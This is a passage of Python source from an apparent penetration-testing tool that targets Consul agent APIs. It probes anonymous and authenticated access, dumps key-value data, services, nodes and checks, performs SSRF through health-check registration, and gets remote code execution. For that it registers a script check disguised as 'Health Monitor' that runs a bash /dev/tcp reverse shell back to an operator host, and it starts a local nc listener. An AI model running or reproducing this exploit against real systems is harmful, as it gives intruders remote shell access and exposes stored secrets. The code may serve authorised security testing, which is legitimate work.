        "Notes": f"Target={target_url}",
        "HTTP": target_url,
        "Method": "GET",
        "Interval": f"{interval_seconds}s",
        "Timeout": f"{timeout_seconds}s",
        "TLSSkipVerify": True,
    }
    result: dict[str, Any] = {
        "target_url": target_url,
        "check_id": check_id,
        "registered": False,
        "register_error": None,
        "status": None,
        "output": None,
        "poll_error": None,
        "deregistered": None,
        "deregister_error": None,
    }
    status, _resp_payload, error = _consul_put_json(
        host,
        port,
        "/v1/agent/check/register",
        timeout,
        payload,
        scheme=scheme,
        insecure=insecure,
        headers=headers,
    )
    if error:
        result["register_error"] = error
        return result
    if status not in {200, 204}:
        result["register_error"] = f"status={status}"
        return result
    result["registered"] = True
    try:
        poll_sleep = min(0.6, max(0.2, timeout / 8))
        poll_deadline = time.monotonic() + max(
            4.0,
            float(timeout_seconds + interval_seconds + 2),
            timeout * 2.0,
        )
        while time.monotonic() < poll_deadline:
            time.sleep(poll_sleep)
            _checks_status, checks_payload, checks_error = _consul_get_checks(
                host,
                port,
                timeout,
                scheme=scheme,
                insecure=insecure,
                headers=headers,
            )
            if checks_error:
                result["poll_error"] = checks_error
                continue
            if not isinstance(checks_payload, dict):
                continue
            entry = checks_payload.get(check_id)
            if not isinstance(entry, dict):
                continue
            raw_status = entry.get("Status")
            if isinstance(raw_status, str) and raw_status.strip():
                result["status"] = raw_status.strip()
            raw_output = entry.get("Output")
            if isinstance(raw_output, str) and raw_output.strip():
                result["output"] = raw_output.strip()
            # Consul often creates checks with an initial "critical" before the first real
            # execution. Prefer waiting for Output so the user sees the actual probe result.
            if result["status"] == "passing":
                break
            if result["status"] in {"warning", "critical"} and result["output"]:
                break
    finally:
        dereg_status, dereg_error = _consul_put_no_body(
            host,
            port,
            f"/v1/agent/check/deregister/{urllib.parse.quote(check_id, safe='')}",
            timeout,
            scheme=scheme,
            insecure=insecure,
            headers=headers,
        )
        if dereg_error is None and dereg_status in {200, 204}:
            result["deregistered"] = True
        else:
            result["deregister_error"] = dereg_error or f"status={dereg_status}"
    return result


def _revshell_wait_seconds(timeout: float) -> float:
    try:
        raw = float(timeout)
    except (TypeError, ValueError):
        raw = 0.0
    # Wait long enough for the first 10s interval execution plus a small scheduler slack.
    wait = max(
        _CONSUL_REVSHELL_MIN_WAIT_SECONDS,
        raw,
        float(_CONSUL_REVSHELL_CHECK_INTERVAL_SECONDS) + _CONSUL_REVSHELL_SCHEDULER_SLACK_SECONDS,
    )
    wait = min(_CONSUL_REVSHELL_MAX_WAIT_SECONDS, wait)
    return wait


def _start_local_nc_listener(port: int) -> dict[str, Any]:
    port_value = int(port)
    nc_path = shutil.which("nc")
    rlwrap_path = shutil.which("rlwrap")
    cmd: list[str]
    if rlwrap_path and nc_path:
        cmd = ["rlwrap", "-cAr", "nc", "-lnvp", str(port_value)]
    elif nc_path:
        cmd = ["nc", "-lnvp", str(port_value)]
    else:
        cmd = ["nc", "-lnvp", str(port_value)]
    result: dict[str, Any] = {
        "attempted": True,
        "cmd": " ".join(cmd),
        "port": port_value,
        "started": False,
        "pid": None,
        "process": None,
        "error": None,
    }
    try:
        proc = subprocess.Popen(  # noqa: S603
            cmd,
        )
    except FileNotFoundError:
        if not nc_path:
            result["error"] = "nc not found in PATH"
        else:
            result["error"] = f"{cmd[0]} not found in PATH"
        return result
    except OSError as exc:
        result["error"] = str(exc)
        return result

    time.sleep(0.20)
    rc = proc.poll()
    if rc is None:
        result["started"] = True
        result["pid"] = proc.pid
        result["process"] = proc
        return result

    result["error"] = f"nc exited rc={rc}"
    return result


def _consul_error_detail_text(payload: Any) -> str | None:
    if payload is None:
        return None
    if isinstance(payload, str):
        text = payload.strip()
        return text or None
    if isinstance(payload, (dict, list)):
        try:
            text = json.dumps(payload, ensure_ascii=False, separators=(",", ":"))
        except (TypeError, ValueError):
            text = str(payload)
        text = text.strip()
        return text or None
    text = str(payload).strip()
    return text or None


def _consul_script_revshell(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None,
    lhost: str | None,
    lport: int | None,
    payload_cmd: str | None = None,
    check_id: str | None = None,
    wait_after_register: bool = True,
) -> dict[str, Any]:
    auto_cleanup = False
    check_id_value = str(check_id or "").strip() or f"rev-rp-{int(time.time())}-{secrets.token_hex(4)}"
    payload_override = str(payload_cmd or "").strip() or None
    if payload_override:
        script_inner = payload_override
        listener = "custom"
    else:
        if not lhost or lport is None:
            return {
                "attempted": False,
                "listener": None,
                "check_id": check_id_value,
                "script": None,
                "register_mode": None,
                "registered": False,
                "register_status": None,
                "register_error": "missing revshell target (--lhost/--lport) and no --payload provided",
                "wait_seconds": None,
                "auto_cleanup": auto_cleanup,
                "deregistered": None,
                "deregister_status": None,
                "deregister_error": None,
            }
        script_inner = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1 & disown"
        listener = f"{lhost}:{lport}"
    script = f"bash -c {shlex.quote(script_inner)}"
    script_args = ["bash", "-c", script_inner]
    payload_base = {
        "ID": check_id_value,
        "Name": "Health Monitor",
        "Interval": f"{_CONSUL_REVSHELL_CHECK_INTERVAL_SECONDS}s",
        "Timeout": f"{_CONSUL_REVSHELL_CHECK_TIMEOUT_SECONDS}s",
    }
    payload_variants: list[tuple[str, dict[str, Any]]] = [
        ("Script", dict(payload_base, Script=script)),
        ("Args", dict(payload_base, Args=script_args)),
    ]
    result: dict[str, Any] = {
        "attempted": True,
        "listener": listener,
        "check_id": check_id_value,
        "script": script,
        "payload_override": payload_override,
        "register_mode": None,
        "registered": False,
        "register_status": None,
        "register_error": None,
        "wait_seconds": None,
        "auto_cleanup": auto_cleanup,
        "deregistered": None,
        "deregister_status": None,
        "deregister_error": None,
    }
    last_register_status = 0
    last_register_error: str | None = None
    for idx, (register_mode, payload) in enumerate(payload_variants):
        payload_script = payload.get("Script")
        if isinstance(payload_script, str) and payload_script.strip():
            result["script"] = payload_script.strip()
        else:
            payload_args = payload.get("Args")
            if isinstance(payload_args, list):
                args_preview = [str(arg).strip() for arg in payload_args if str(arg).strip()]
                if args_preview:
                    result["script"] = " ".join(args_preview)
        status, resp_payload, error = _consul_put_json(
            host,
            port,
            "/v1/agent/check/register",
            timeout,
            payload,
            scheme=scheme,
            insecure=insecure,
            headers=headers,
        )
        result["register_status"] = status
        result["register_mode"] = register_mode
        if error:
            result["register_error"] = error
            return result
        if status in {200, 204}:
            result["registered"] = True
            break

        detail = _consul_error_detail_text(resp_payload)
        last_register_status = status
        if detail:
            last_register_error = f"status={status} detail={detail}"
        else:
            last_register_error = f"status={status}"

        # Compatibility fallback: some Consul versions reject "Script" and require "Args".
        if not (status == 400 and idx < len(payload_variants) - 1):
            break

    if not result["registered"]:
        result["register_status"] = last_register_status or result.get("register_status")
        result["register_error"] = last_register_error or str(result.get("register_error") or "register failed")
        return result

    if wait_after_register:
        wait_seconds = _revshell_wait_seconds(timeout)
        result["wait_seconds"] = wait_seconds
        time.sleep(wait_seconds)
    else:
        result["wait_seconds"] = 0.0
    return result


def _consul_script_revshell_cleanup(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None,
    check_id: str | None = None,
    check_id_prefix: str = _CONSUL_REVSHELL_CHECK_ID_PREFIX,
) -> dict[str, Any]:
    target_check_id = str(check_id or "").strip() or None
    target_mode = "id" if target_check_id else "prefix"
    result: dict[str, Any] = {
        "action": "delete",
        "target_mode": target_mode,
        "target_check_id": target_check_id,
        "check_id_prefix": check_id_prefix,
        "queried": False,
        "query_status": None,
        "query_error": None,
        "matched": 0,
        "deleted": 0,
        "items": [],
    }
    checks_status, checks_payload, checks_error = _consul_get_checks(
        host,
        port,
        timeout,
        scheme=scheme,
        insecure=insecure,
        headers=headers,
    )
    result["query_status"] = checks_status
    if checks_error:
        result["query_error"] = checks_error
        return result
    result["queried"] = True
    if not isinstance(checks_payload, dict):
        result["query_error"] = "invalid checks response"
        return result

    if target_check_id:
        check_ids = [
            str(raw_check_id)
            for raw_check_id in sorted(checks_payload.keys(), key=lambda value: str(value))
            if str(raw_check_id) == target_check_id
        ]
    else:
        check_ids = [
            str(raw_check_id)
            for raw_check_id in sorted(checks_payload.keys(), key=lambda value: str(value))
            if str(raw_check_id).startswith(check_id_prefix)
        ]
    result["matched"] = len(check_ids)

    items: list[dict[str, Any]] = []
    deleted = 0
    for check_id in check_ids:
        dereg_status, dereg_error = _consul_put_no_body(
            host,
            port,
            f"/v1/agent/check/deregister/{urllib.parse.quote(check_id, safe='')}",
            timeout,
            scheme=scheme,
            insecure=insecure,
            headers=headers,
        )
        item = {
            "check_id": check_id,
            "ok": False,
            "status": dereg_status,
            "error": None,
        }
        if dereg_error is None and dereg_status in {200, 204}:
            item["ok"] = True
            deleted += 1
        else:
            item["error"] = dereg_error or f"status={dereg_status}"
        items.append(item)
    result["items"] = items
    result["deleted"] = deleted
    return result


def _audit_consul_host_core(
    host: str,
    port: int,
    timeout: float,
    retries: int,
    *,
    token: str | None,
    username: str | None,
    password: str | None,
    do_ssrf: bool,
    ssrf_urls: list[str],
    show_keys: bool,
    kv_key: str | None,
    dump_requested: bool,
    dump_all_requested: bool,
    show_services: bool,
    show_agents: bool,
    show_checks: bool,
    check_dump_id: str | None,
    show_nodes: bool,
    service_name: str | None,
    service_dump_name: str | None,
    agent_dump_name: str | None,
    node_dump_name: str | None,
    delete_service: bool,
    service_args: str | None,
    revshell_enabled: bool,
    delete_revshell: bool,
    revshell_listen: bool,
    revshell_host: str | None,
    revshell_port: int | None,
    revshell_payload: str | None,
    revshell_check_id: str | None,
    preferred_scheme: str | None = None,
    dump_limit: int | None = None,
) -> dict[str, Any]:
    attempts = max(1, retries + 1)
    last_error = "connection failed"

    for attempt in range(attempts):
        try:
            started = time.monotonic()
            is_consul, scheme, insecure_effective, tls_auto_insecure, leader, probe_error = _probe_consul_scheme(
                host,
                port,
                timeout,
                preferred_scheme=preferred_scheme,
            )
            if not is_consul:
                return {
                    "timestamp": utc_now_iso(),
                    "host": host,
                    "port": port,
                    "is_consul": False,
                    "status": "fail" if probe_error else "not_consul",
                    "scheme": None,
                    "insecure_effective": False,
                    "tls_auto_insecure": False,
                    "leader": None,
                    "version": None,
                    "anonymous_scopes": {},
                    "auth_mode": None,
                    "auth_valid": None,
                    "auth_scopes": {},
                    "auth_error": None,
                    "anonymous_self_ok": None,
                    "anonymous_self_error": None,
                    "local_script_checks": None,
                    "remote_script_checks": None,
                    "rce": False,
                    "ssrf_enabled": bool(do_ssrf),
                    "ssrf_results": [],
                    "script_revshell": None,
                    "keys_requested": bool(show_keys),
                    "kv_key_requested": kv_key,
                    "dump_requested": bool(dump_requested),
                    "dump_all_requested": bool(dump_all_requested),
                    "kv_keys_list": None,
                    "kv_keys_error": None,
                    "kv_dump_items": None,
                    "kv_dump_error": None,
                    "services_list_requested": bool(show_services),
                    "service_dump_name": service_dump_name,
                    "services_list_source": None,
                    "services_list": None,
                    "services_list_error": None,
                    "service_instances": None,
                    "service_instances_errors": None,
                    "agents_list_requested": bool(show_agents),
                    "agent_dump_name": agent_dump_name,
                    "agents_list_source": None,
                    "agents_list": None,
                    "agents_list_error": None,
                    "checks_list_requested": bool(show_checks),
                    "check_dump_id": check_dump_id,
                    "checks_list_source": None,
                    "checks_list": None,
                    "checks_list_error": None,
                    "nodes_list_requested": bool(show_nodes),
                    "node_dump_name": node_dump_name,
                    "nodes_list_source": None,
                    "nodes_list": None,
                    "nodes_list_error": None,
                    "service_result": None,
                    "service_args": service_args,
                    "error": probe_error or "not a Consul API",
                    "elapsed_ms": int((time.monotonic() - started) * 1000),
                }

            assert scheme is not None

            anonymous_scopes = _consul_access_matrix(
                host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=None
            )
            anonymous_self = _agent_self_probe(
                host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=None
            )

            auth_mode = None
            auth_valid: bool | None = None
            auth_error: str | None = None
            auth_scopes: dict[str, Any] = {}
            auth_self: dict[str, Any] | None = None
            auth_identity: dict[str, Any] | None = None

            auth_headers = _consul_headers(token, username, password)
            if token:
                auth_mode = "token"
            elif username is not None or password is not None:
                auth_mode = "basic"

            if auth_mode:
                auth_scopes = _consul_access_matrix(
                    host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=auth_headers
                )
                auth_self = _agent_self_probe(
                    host, port, timeout, scheme=scheme, insecure=insecure_effective, headers=auth_headers
                )
                if auth_mode == "token":
                    auth_identity = _acl_token_self_probe(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=auth_headers,
                    )
                    identity_ok = auth_identity.get("ok")
                    auth_valid = identity_ok if isinstance(identity_ok, bool) else None
                    if auth_valid is not True and auth_identity.get("error"):
                        auth_error = str(auth_identity.get("error"))
                else:
                    auth_valid = _basic_credential_verdict(anonymous_scopes, auth_scopes, anonymous_self, auth_self)
                    if auth_valid is False and _no_scopes_ok(auth_scopes):
                        for name in _CONSUL_SCOPE_NAMES:
                            entry = auth_scopes.get(name) or {}
                            if entry.get("error"):
                                auth_error = str(entry.get("error"))
                                break
                    if auth_error is None and isinstance(auth_self, dict) and auth_self.get("error"):
                        auth_error = str(auth_self.get("error"))

            version = None
            local_script_checks = None
            remote_script_checks = None
            for candidate in (anonymous_self, auth_self or {}):
                if not isinstance(candidate, dict):
                    continue
                if (
                    version is None
                    and isinstance(candidate.get("version"), str)
                    and str(candidate.get("version")).strip()
                ):
                    version = str(candidate.get("version")).strip()
                if local_script_checks is None:
                    local_script_checks = candidate.get("local_script_checks")
                if remote_script_checks is None:
                    remote_script_checks = candidate.get("remote_script_checks")

            rce = _script_check_rce_potential(local_script_checks, remote_script_checks)

            def _preferred_headers_for_scope(
                scope_name: str | None = None,
                *,
                _auth_mode: str | None = auth_mode,
                _auth_valid: bool | None = auth_valid,
                _auth_headers: dict[str, str] = auth_headers,
                _anonymous_scopes: dict[str, Any] = anonymous_scopes,
            ) -> tuple[dict[str, str] | None, str]:
                if http_auth_header_context().custom_header_names:
                    return (_auth_headers if _auth_mode and _auth_valid is True else None), "custom_headers"
                if _auth_mode and _auth_valid is True:
                    return _auth_headers, "auth"
                if scope_name and bool((_anonymous_scopes.get(scope_name) or {}).get("ok")):
                    return None, "anonymous"
                return None, "anonymous"

            def _can_fallback_to_anonymous(
                scope_name: str | None = None,
                *,
                _anonymous_scopes: dict[str, Any] = anonymous_scopes,
            ) -> bool:
                if http_auth_header_context().custom_header_names:
                    return False
                if scope_name is None:
                    return True
                return bool((_anonymous_scopes.get(scope_name) or {}).get("ok"))

            kv_keys_list: list[str] | None = None
            kv_keys_error: str | None = None
            kv_dump_items: list[dict[str, Any]] | None = None
            kv_dump_error: str | None = None
            # With --dump --keys, treat --keys as a KV dump scope selector, not an extra keys-only section.
            do_kv_list = bool(show_keys and not dump_requested)
            replay_state = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
            discovering_kv = (
                isinstance(replay_state, ConsulLifecycleState) and replay_state.discovery_collector is not None
            )
            do_kv_dump = bool(dump_requested and (dump_all_requested or kv_key or show_keys or discovering_kv))
            if do_kv_list or do_kv_dump:
                kv_headers, _kv_source = _preferred_headers_for_scope("kv")
                if do_kv_list:
                    kv_keys_list, kv_keys_error = _consul_kv_keys_list(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=kv_headers,
                    )
                    if kv_keys_list is None and kv_headers is not None and _can_fallback_to_anonymous("kv"):
                        kv_keys_list, kv_keys_error = _consul_kv_keys_list(
                            host,
                            port,
                            timeout,
                            scheme=scheme,
                            insecure=insecure_effective,
                            headers=None,
                        )
                if do_kv_dump:
                    kv_dump_items, kv_dump_error = _consul_kv_dump(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=kv_headers,
                        key_name=kv_key,
                    )
                    if kv_dump_items is None and kv_headers is not None and _can_fallback_to_anonymous("kv"):
                        kv_dump_items, kv_dump_error = _consul_kv_dump(
                            host,
                            port,
                            timeout,
                            scheme=scheme,
                            insecure=insecure_effective,
                            headers=None,
                            key_name=kv_key,
                        )
                    if kv_key is None:
                        kv_dump_items = _limit_dump_items(kv_dump_items, dump_limit)

            services_list: list[dict[str, Any]] | None = None
            services_list_error: str | None = None
            services_list_source: str | None = None
            service_instances: dict[str, list[dict[str, Any]]] | None = None
            service_instances_errors: dict[str, str] | None = None
            agent_checks_for_services: dict[str, Any] | None = None
            if show_services:
                list_headers, services_list_source = _preferred_headers_for_scope("services")
                services_list, services_list_error = _consul_catalog_services_list(
                    host,
                    port,
                    timeout,
                    scheme=scheme,
                    insecure=insecure_effective,
                    headers=list_headers,
                )
                if services_list is None and list_headers is not None and _can_fallback_to_anonymous("services"):
                    services_list, services_list_error = _consul_catalog_services_list(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=None,
                    )
                    services_list_source = "anonymous"
                if isinstance(services_list, list) and service_dump_name:
                    services_list = [
                        item
                        for item in services_list
                        if isinstance(item, dict) and str(item.get("name") or "").strip() == service_dump_name
                    ]
                elif dump_requested and isinstance(services_list, list):
                    services_list = _limit_dump_items(services_list, dump_limit)
                if dump_requested:
                    names_for_details: list[str] = []
                    if isinstance(services_list, list):
                        names_for_details = [
                            str(item.get("name") or "").strip()
                            for item in services_list
                            if isinstance(item, dict) and str(item.get("name") or "").strip()
                        ]
                    elif service_dump_name:
                        names_for_details = [service_dump_name]
                    elif dump_limit is not None:
                        names_for_details = names_for_details[:dump_limit]
                    if names_for_details:
                        service_instances = {}
                        service_instances_errors = {}
                        checks_headers, _checks_source = _preferred_headers_for_scope("agents")
                        _checks_status, checks_payload, _checks_error = _consul_get_checks(
                            host,
                            port,
                            timeout,
                            scheme=scheme,
                            insecure=insecure_effective,
                            headers=checks_headers,
                        )
                        if (
                            checks_payload is None
                            and checks_headers is not None
                            and _can_fallback_to_anonymous("agents")
                        ):
                            _checks_status, checks_payload, _checks_error = _consul_get_checks(
                                host,
                                port,
                                timeout,
                                scheme=scheme,
                                insecure=insecure_effective,
                                headers=None,
                            )
                        if isinstance(checks_payload, dict):
                            agent_checks_for_services = checks_payload
                        for svc_name in names_for_details:
                            detail_headers, _detail_source = _preferred_headers_for_scope("services")
                            details, details_error = _consul_health_service_instances(
                                host,
                                port,
                                svc_name,
                                timeout,
                                scheme=scheme,
                                insecure=insecure_effective,
                                headers=detail_headers,
                                agent_checks=agent_checks_for_services,
                            )
                            if (
                                details is None
                                and detail_headers is not None
                                and _can_fallback_to_anonymous("services")
                            ):
                                details, details_error = _consul_health_service_instances(
                                    host,
                                    port,
                                    svc_name,
                                    timeout,
                                    scheme=scheme,
                                    insecure=insecure_effective,
                                    headers=None,
                                    agent_checks=agent_checks_for_services,
                                )
                            if isinstance(details, list):
                                service_instances[svc_name] = details
                            elif details_error:
                                service_instances_errors[svc_name] = details_error

            agents_list: list[dict[str, Any]] | None = None
            agents_list_error: str | None = None
            agents_list_source: str | None = None
            if show_agents:
                list_headers, agents_list_source = _preferred_headers_for_scope("agents")
                agents_list, agents_list_error = _consul_agent_members_list(
                    host,
                    port,
                    timeout,
                    scheme=scheme,
                    insecure=insecure_effective,
                    headers=list_headers,
                )
                if agents_list is None and list_headers is not None and _can_fallback_to_anonymous("agents"):
                    agents_list, agents_list_error = _consul_agent_members_list(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=None,
                    )
                    agents_list_source = "anonymous"
                if isinstance(agents_list, list) and agent_dump_name:
                    agents_list = [
                        item
                        for item in agents_list
                        if isinstance(item, dict) and str(item.get("name") or "").strip() == agent_dump_name
                    ]
                elif dump_requested and isinstance(agents_list, list):
                    agents_list = _limit_dump_items(agents_list, dump_limit)

            checks_list: list[dict[str, Any]] | None = None
            checks_list_error: str | None = None
            checks_list_source: str | None = None
            if show_checks:
                list_headers, checks_list_source = _preferred_headers_for_scope("agents")
                _checks_status, checks_payload, checks_list_error = _consul_get_checks(
                    host,
                    port,
                    timeout,
                    scheme=scheme,
                    insecure=insecure_effective,
                    headers=list_headers,
                )
                if checks_payload is None and list_headers is not None and _can_fallback_to_anonymous("agents"):
                    _checks_status, checks_payload, checks_list_error = _consul_get_checks(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=None,
                    )
                    checks_list_source = "anonymous"
                if isinstance(checks_payload, dict):
                    checks_list = _consul_agent_checks_list(checks_payload)
                    if check_dump_id:
                        checks_list = [
                            item
                            for item in checks_list
                            if isinstance(item, dict) and str(item.get("check_id") or "").strip() == check_dump_id
                        ]
                    elif dump_requested:
                        checks_list = _limit_dump_items(checks_list, dump_limit) or []
                    checks_list_error = None

            nodes_list: list[dict[str, Any]] | None = None
            nodes_list_error: str | None = None
            nodes_list_source: str | None = None
            if show_nodes:
                list_headers, nodes_list_source = _preferred_headers_for_scope(None)
                nodes_list, nodes_list_error = _consul_catalog_nodes_list(
                    host,
                    port,
                    timeout,
                    scheme=scheme,
                    insecure=insecure_effective,
                    headers=list_headers,
                )
                if nodes_list is None and list_headers is not None and _can_fallback_to_anonymous(None):
                    nodes_list, nodes_list_error = _consul_catalog_nodes_list(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=None,
                    )
                    nodes_list_source = "anonymous"
                if isinstance(nodes_list, list) and node_dump_name:
                    nodes_list = [
                        item
                        for item in nodes_list
                        if isinstance(item, dict) and str(item.get("name") or "").strip() == node_dump_name
                    ]
                elif dump_requested and isinstance(nodes_list, list):
                    nodes_list = _limit_dump_items(nodes_list, dump_limit)

            service_result: dict[str, Any] | None = None
            if service_name:
                service_headers = auth_headers if auth_mode and auth_valid is True else None
                service_result = _consul_service_action(
                    host,
                    port,
                    timeout,
                    scheme=scheme,
                    insecure=insecure_effective,
                    headers=service_headers,
                    service_name=service_name,
                    delete=delete_service,
                    service_args=service_args,
                )

            ssrf_results: list[dict[str, Any]] = []
            if do_ssrf and ssrf_urls:
                ssrf_headers = auth_headers if auth_mode and auth_valid is True else None
                for target_url in ssrf_urls:
                    ssrf_results.append(
                        _consul_ssrf_probe(
                            host,
                            port,
                            timeout,
                            scheme=scheme,
                            insecure=insecure_effective,
                            headers=ssrf_headers,
                            target_url=target_url,
                        )
                    )

            script_revshell_result: dict[str, Any] | None = None
            if revshell_enabled or delete_revshell:
                # Keep behavior consistent with other active operations (SSRF/service actions):
                # if user supplied auth, try it for the agent write endpoint.
                script_headers = auth_headers if auth_mode and auth_valid is True else None
                if delete_revshell:
                    script_revshell_result = _consul_script_revshell_cleanup(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=script_headers,
                        check_id=revshell_check_id,
                    )
                elif rce and revshell_host and revshell_port:
                    script_revshell_result = _consul_script_revshell(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=script_headers,
                        lhost=revshell_host,
                        lport=revshell_port,
                        payload_cmd=revshell_payload,
                        check_id=revshell_check_id,
                        wait_after_register=not revshell_listen,
                    )
                elif rce and revshell_payload:
                    script_revshell_result = _consul_script_revshell(
                        host,
                        port,
                        timeout,
                        scheme=scheme,
                        insecure=insecure_effective,
                        headers=script_headers,
                        lhost=None,
                        lport=None,
                        payload_cmd=revshell_payload,
                        check_id=revshell_check_id,
                        wait_after_register=not revshell_listen,
                    )

            return {
                "timestamp": utc_now_iso(),
                "host": host,
                "port": port,
                "is_consul": True,
                "status": "ok",
                "scheme": scheme,
                "insecure_effective": bool(insecure_effective),
                "tls_auto_insecure": bool(tls_auto_insecure),
                "leader": leader,
                "version": version,
                "anonymous_scopes": anonymous_scopes,
                "auth_mode": auth_mode,
                "auth_valid": auth_valid,
                "auth_scopes": auth_scopes,
                "auth_error": auth_error,
                "auth_identity": auth_identity,
                "auth_identity_ok": auth_identity.get("ok") if auth_identity else None,
                "auth_identity_error": auth_identity.get("error") if auth_identity else None,
                "anonymous_self_ok": anonymous_self.get("ok"),
                "anonymous_self_error": anonymous_self.get("error"),
                **_custom_header_scope_fields(
                    anonymous_scopes, anonymous_self, auth_scopes, auth_headers, auth_mode, auth_valid
                ),
                "local_script_checks": local_script_checks,
                "remote_script_checks": remote_script_checks,
                "rce": rce,
                "ssrf_enabled": bool(do_ssrf),
                "ssrf_results": ssrf_results,
                "keys_requested": bool(show_keys),
                "kv_key_requested": kv_key,
                "dump_requested": bool(dump_requested),
                "dump_all_requested": bool(dump_all_requested),
                "kv_keys_list": kv_keys_list,
                "kv_keys_error": kv_keys_error,
                "kv_dump_items": kv_dump_items,
                "kv_dump_error": kv_dump_error,
                "services_list_requested": bool(show_services),
                "service_dump_name": service_dump_name,
                "services_list_source": services_list_source,
                "services_list": services_list,
                "services_list_error": services_list_error,
                "service_instances": service_instances,
                "service_instances_errors": service_instances_errors,
                "agents_list_requested": bool(show_agents),
                "agent_dump_name": agent_dump_name,
                "agents_list_source": agents_list_source,
                "agents_list": agents_list,
                "agents_list_error": agents_list_error,
                "checks_list_requested": bool(show_checks),
                "check_dump_id": check_dump_id,
                "checks_list_source": checks_list_source,
                "checks_list": checks_list,
                "checks_list_error": checks_list_error,
                "nodes_list_requested": bool(show_nodes),
                "node_dump_name": node_dump_name,
                "nodes_list_source": nodes_list_source,
                "nodes_list": nodes_list,
                "nodes_list_error": nodes_list_error,
                "service_result": service_result,
                "service_args": service_args,
                "script_revshell": script_revshell_result,
                "error": None,
                "elapsed_ms": int((time.monotonic() - started) * 1000),
            }
        except (OSError, ValueError) as exc:
            last_error = str(exc)
            if attempt >= attempts - 1:
                break
            time.sleep(_retry_delay(attempt))

    return {
        "timestamp": utc_now_iso(),
        "host": host,
        "port": port,
        "is_consul": False,
        "status": "fail",
        "scheme": None,
        "insecure_effective": False,
        "tls_auto_insecure": False,
        "leader": None,
        "version": None,
        "anonymous_scopes": {},
        "auth_mode": None,
        "auth_valid": None,
        "auth_scopes": {},
        "auth_error": None,
        "anonymous_self_ok": None,
        "anonymous_self_error": None,
        "local_script_checks": None,
        "remote_script_checks": None,
        "rce": False,
        "ssrf_enabled": bool(do_ssrf),
        "ssrf_results": [],
        "keys_requested": bool(show_keys),
        "kv_key_requested": kv_key,
        "dump_requested": bool(dump_requested),
        "dump_all_requested": bool(dump_all_requested),
        "kv_keys_list": None,
        "kv_keys_error": None,
        "kv_dump_items": None,
        "kv_dump_error": None,
        "services_list_requested": bool(show_services),
        "service_dump_name": service_dump_name,
        "services_list_source": None,
        "services_list": None,
        "services_list_error": None,
        "service_instances": None,
        "service_instances_errors": None,
        "agents_list_requested": bool(show_agents),
        "agent_dump_name": agent_dump_name,
        "agents_list_source": None,
        "agents_list": None,
        "agents_list_error": None,
        "checks_list_requested": bool(show_checks),
        "check_dump_id": check_dump_id,
        "checks_list_source": None,
        "checks_list": None,
        "checks_list_error": None,
        "nodes_list_requested": bool(show_nodes),
        "node_dump_name": node_dump_name,
        "nodes_list_source": None,
        "nodes_list": None,
        "nodes_list_error": None,
        "service_result": None,
        "service_args": service_args,
        "script_revshell": None,
        "error": _friendly_error_text(last_error or "connection failed"),
        "elapsed_ms": None,
    }


def _consul_service_status(
    anonymous_scopes: dict[str, Any],
    *,
    auth_mode: str | None,
    auth_valid: bool | None,
    auth_required: bool | None,
) -> str:
    if http_auth_header_context().custom_header_names:
        return (
            "valid_credentials" if auth_valid is True else "invalid_credentials" if auth_valid is False else "detected"
        )
    if auth_mode:
        if auth_valid is True:
            return "valid_credentials"
        if auth_valid is False:
            if _all_scopes_ok(anonymous_scopes) and not auth_required:
                return "invalid_credentials_anonymous"
            return "auth_required" if auth_required is True else "unknown_auth"
        if _all_scopes_ok(anonymous_scopes) and auth_required is False:
            return "open_no_auth"
        return "unknown_auth"
    if _all_scopes_ok(anonymous_scopes) and not auth_required:
        return "open_no_auth"
    if auth_required is True:
        return "auth_required"
    return "unknown_auth"


def _call_audit_consul_host_with_thread_debug(
    host: str,
    port: int,
    timeout: float,
    retries: int,
    *,
    token: str | None,
    username: str | None,
    password: str | None,
    do_ssrf: bool,
    ssrf_urls: list[str],
    show_keys: bool,
    kv_key: str | None,
    dump_requested: bool,
    dump_all_requested: bool,
    show_services: bool,
    show_agents: bool,
    show_checks: bool,
    check_dump_id: str | None,
    show_nodes: bool,
    service_name: str | None,
    service_dump_name: str | None,
    agent_dump_name: str | None,
    node_dump_name: str | None,
    delete_service: bool,
    service_args: str | None,
    revshell_enabled: bool,
    delete_revshell: bool,
    revshell_listen: bool,
    revshell_host: str | None,
    revshell_port: int | None,
    revshell_payload: str | None,
    revshell_check_id: str | None,
    preferred_scheme: str | None,
    debug: bool,
    run_deep_checks: bool,
    debug_emit: Callable[[str], None] | None,
    dump_limit: int | None = None,
) -> dict[str, Any]:
    def _invoke() -> dict[str, Any]:
        try:
            return _audit_consul_host(
                host,
                port,
                timeout,
                retries,
                token=token,
                username=username,
                password=password,
                do_ssrf=do_ssrf,
                ssrf_urls=ssrf_urls,
                show_keys=show_keys,
                kv_key=kv_key,
                dump_requested=dump_requested,
                dump_all_requested=dump_all_requested,
                show_services=show_services,
                show_agents=show_agents,
                show_checks=show_checks,
                check_dump_id=check_dump_id,
                show_nodes=show_nodes,
                service_name=service_name,
                service_dump_name=service_dump_name,
                agent_dump_name=agent_dump_name,
                node_dump_name=node_dump_name,
                delete_service=delete_service,
                service_args=service_args,
                revshell_enabled=revshell_enabled,
                delete_revshell=delete_revshell,
                revshell_listen=revshell_listen,
                revshell_host=revshell_host,
                revshell_port=revshell_port,
                revshell_payload=revshell_payload,
                revshell_check_id=revshell_check_id,
                preferred_scheme=preferred_scheme,
                debug=debug,
